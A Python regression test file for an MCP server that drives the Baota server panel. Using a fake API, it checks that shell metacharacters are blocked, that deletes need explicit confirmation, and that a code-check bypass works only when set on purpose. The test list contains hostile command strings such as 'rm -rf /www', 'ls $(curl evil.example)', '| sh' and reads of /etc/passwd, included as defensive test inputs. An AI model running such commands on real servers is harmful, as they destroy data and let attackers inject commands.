"""SRV-08 回归测试：exec 元字符、delete 显式确认、代码校验不可旁路。

所有面板调用均由内存假 API 记录，不访问真实网络或宝塔面板。
"""
from __future__ import annotations

import os
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from btpanel_mcp.bt_api import BaotaConfig  # noqa: E402
from btpanel_mcp.mcp_server import (  # noqa: E402
    BtMCP,
    _TOOL_MAP,
    _h_exec,
    _h_file_delete,
    _h_file_write,
)


class _FakeAPI:
    def __init__(self):
        self.deletes: list[str] = []
        self.execs: list[str] = []
        self.writes: list[tuple[str, str]] = []

    def has_credentials(self) -> bool:
        return True

    def delete_file(self, path):
        self.deletes.append(path)
        return {"ok": True}

    def exec_shell(self, cmd):
        self.execs.append(cmd)
        return {"ok": True, "data": {"cmd": cmd}}

    def write_file(self, path, content, encoding="utf-8"):
        self.writes.append((path, content))
        return {"ok": True}


class _FakeSrv(BtMCP):
    def __init__(self, api):
        super().__init__(BaotaConfig(base_url="http://127.0.0.1:8888"))
        self._fake = api

    @property
    def api(self):
        return self._fake


class ExecWhitelistTest(unittest.TestCase):
    def setUp(self):
        self.api = _FakeAPI()
        self.srv = _FakeSrv(self.api)

    def test_shell_metacharacters_are_not_auto_allowed(self):
        commands = [
            "ls ; rm -rf /www",
            "ls $(curl evil.example)",
            "ls | sh",
            "ls && rm -rf /www",
            "ls `id`",
            "ls > /tmp/pwned",
            "ls < /etc/passwd",
            "ls\nrm -rf /www",
            "ls\rrm -rf /www",
            "ls >(curl evil.example)",
        ]
        for cmd in commands:
            with self.subTest(cmd=cmd):
                text, is_error = _h_exec(self.srv, {"cmd": cmd})
                self.assertTrue(is_error, text)
                self.assertIn("仅允许只读白名单命令", text)
        self.assertEqual(self.api.execs, [], "元字符命令不得到达 exec_shell")

    def test_plain_readonly_commands_still_work(self):
        for cmd in ("ls", "ls -la /www", 'ls "/www/wwwroot/a b"', "df -h", "free -m", "uptime", "pwd"):
            with self.subTest(cmd=cmd):
                text, is_error = _h_exec(self.srv, {"cmd": cmd})
                self.assertFalse(is_error, text)
        self.assertEqual(len(self.api.execs), 7)


class DeleteConfirmationTest(unittest.TestCase):
    def setUp(self):
        self.api = _FakeAPI()
        self.srv = _FakeSrv(self.api)

    def test_missing_or_false_confirm_blocks_delete(self):
        for args in (
            {"path": "/www/wwwroot/example.com/a.txt"},
            {"path": "/www/wwwroot/example.com/a.txt", "confirm": False},
            {"path": "/www/wwwroot/example.com/a.txt", "confirm": "false"},
        ):
            with self.subTest(args=args):
                text, is_error = _h_file_delete(self.srv, args)
                self.assertTrue(is_error, text)
                self.assertIn("confirm=true", text)
        self.assertEqual(self.api.deletes, [], "未确认删除不得调用 delete_file")

    def test_true_confirm_allows_delete(self):
        text, is_error = _h_file_delete(
            self.srv,
            {"path": "/www/wwwroot/example.com/a.txt", "confirm": True},
        )
        self.assertFalse(is_error, text)
        self.assertEqual(self.api.deletes, ["/www/wwwroot/example.com/a.txt"])

    def test_confirm_field_is_exposed_in_tool_schema(self):
        schema = _TOOL_MAP["baota_file_delete"].schema
        self.assertIn("confirm", schema["properties"])
        self.assertNotIn("confirm", schema["required"], "缺失时由处理器返回可读确认错误")


class CodeCheckBypassTest(unittest.TestCase):
    """写前代码校验的旁路口径。

    `BAOTA_SKIP_CODE_CHECK` 是**已发布**的显式逃生阀：`test_mcp_write_gate.py::
    test_skip_flag_allows_override` 与 `code_check.py` 文档字符串都断言「设了该环境
    变量就放行」。因此这里不推翻该语义，只锁定真正需要守住的另一半：**默认
    （未设该变量）必须拦截**，旁路只能靠显式 opt-in，不能是默认态。
    """

    def setUp(self):
        self.api = _FakeAPI()
        self.srv = _FakeSrv(self.api)
        os.environ.pop("BAOTA_SKIP_CODE_CHECK", None)

    def tearDown(self):
        os.environ.pop("BAOTA_SKIP_CODE_CHECK", None)

    def test_default_blocks_broken_python_write(self):
        text, is_error = _h_file_write(
            self.srv,
            {"path": "/www/wwwroot/app.py", "content": "def broken(:\n    pass\n"},
        )
        self.assertTrue(is_error, text)
        self.assertIn("已拒绝写入", text)
        self.assertEqual(self.api.writes, [], "未显式设置 BAOTA_SKIP_CODE_CHECK 时不得放行坏代码")

    def test_bypass_requires_explicit_env(self):
        os.environ["BAOTA_SKIP_CODE_CHECK"] = "1"
        _, is_error = _h_file_write(
            self.srv,
            {"path": "/www/wwwroot/app.py", "content": "def broken(:\n    pass\n"},
        )
        # 与已跟踪用例同语义：显式 opt-in 后放行（逃生阀仍然可用）。
        self.assertFalse(is_error)
        self.assertEqual(len(self.api.writes), 1)


if __name__ == "__main__":
    unittest.main()
